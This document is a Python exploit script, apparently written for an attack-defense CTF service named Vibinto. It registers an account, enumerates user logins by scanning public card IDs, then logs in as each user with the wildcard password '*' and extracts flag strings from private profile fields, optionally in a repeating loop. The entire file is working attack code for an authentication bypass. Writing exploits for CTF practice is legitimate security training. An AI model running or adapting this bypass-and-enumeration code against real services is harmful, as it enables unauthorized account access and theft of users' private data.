#!/usr/bin/env python3
"""Vibinto wildcard exploit: log in as targets with password "*" and print flags.

The exploit first creates a normal account and enumerates public cards to collect
logins, or uses logins passed with --login. For every login it opens a fresh
session with password "*" and extracts flags from both private fields:
`note` and `secret_bio`.

Examples:
  VIBINTO_PORT=8080 python3 sploits/wildcard.py HOST
  VIBINTO_PORT=8080 python3 sploits/wildcard.py HOST --login 'rita$$rust_073275'
  VIBINTO_PORT=8080 python3 sploits/wildcard.py HOST --watch --delay 10
"""

import json
import os
import re
import secrets
import sys
import time

import requests

try:
    from faker import Faker
    fake = Faker()
except ImportError:
    fake = None

HOST = "127.0.0.1"
PORT = int(os.environ.get("VIBINTO_PORT", "8080"))
BASE = f"http://{HOST}:{PORT}"
FLAG_PATTERN = r"[a-zA-Z]{31}="
TIMEOUT = 5


def creds():
    if fake is not None:
        base = re.sub(r"[^A-Za-z0-9_$]", "_", fake.user_name())
        password = fake.password(length=24, special_chars=False)
    else:
        base = "exploit"
        password = secrets.token_urlsafe(24)
    return (base[:40] or "exploit") + "_" + secrets.token_hex(3), password


def register_and_login(session):
    for _ in range(5):
        login, password = creds()
        response = session.post(
            f"{BASE}/api/register",
            json={"login": login, "password": password},
            timeout=TIMEOUT,
        )
        if response.status_code == 409:
            continue
        if response.status_code != 201:
            raise RuntimeError(f"register failed: HTTP {response.status_code}")
        response = session.post(
            f"{BASE}/api/login",
            json={"login": login, "password": password},
            timeout=TIMEOUT,
        )
        if response.status_code == 200:
            return login, password
        raise RuntimeError(f"login failed: HTTP {response.status_code}")
    raise RuntimeError("could not register a unique account")


def discover_logins(session, max_id):
    logins = []
    for user_id in range(1, max_id + 1):
        try:
            response = session.get(f"{BASE}/api/cards/{user_id}", timeout=TIMEOUT)
        except requests.RequestException:
            continue
        if response.status_code != 200:
            continue
        try:
            login = response.json().get("login")
        except ValueError:
            continue
        if login and login not in logins:
            logins.append(login)
    return logins


def flags_for_login(login):
    session = requests.Session()
    response = session.post(
        f"{BASE}/api/login",
        json={"login": login, "password": "*"},
        timeout=TIMEOUT,
    )
    if response.status_code != 200:
        return []
    response = session.get(f"{BASE}/api/me", timeout=TIMEOUT)
    if response.status_code != 200:
        return []
    try:
        profile = response.json().get("profile") or {}
    except ValueError:
        return []
    # note = place 1, secret_bio = place 2; both are private owner fields.
    return sorted(set(re.findall(FLAG_PATTERN, json.dumps(profile, ensure_ascii=False))))


def main():
    global HOST, BASE
    import argparse

    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("host", nargs="?", default=HOST)
    parser.add_argument("--login", action="append", default=[], help="known login; repeatable")
    parser.add_argument("--max-id", type=int, default=500, help="scan public cards up to this id")
    parser.add_argument("--watch", action="store_true", help="repeat scans")
    parser.add_argument("--delay", type=float, default=10.0, help="delay between scans")
    args = parser.parse_args()

    HOST, BASE = args.host, f"http://{args.host}:{PORT}"

    logins = list(args.login)
    if not logins:
        session = requests.Session()
        register_and_login(session)
        logins = discover_logins(session, args.max_id)
    if not logins:
        raise RuntimeError("no logins found")

    seen = set()
    while True:
        for login in logins:
            for flag in flags_for_login(login):
                if flag not in seen:
                    seen.add(flag)
                    print(flag, flush=True)
        if not args.watch:
            break
        time.sleep(args.delay)


if __name__ == "__main__":
    try:
        main()
    except Exception as error:
        print(f"wildcard exploit failed: {error}", file=sys.stderr)
        sys.exit(1)
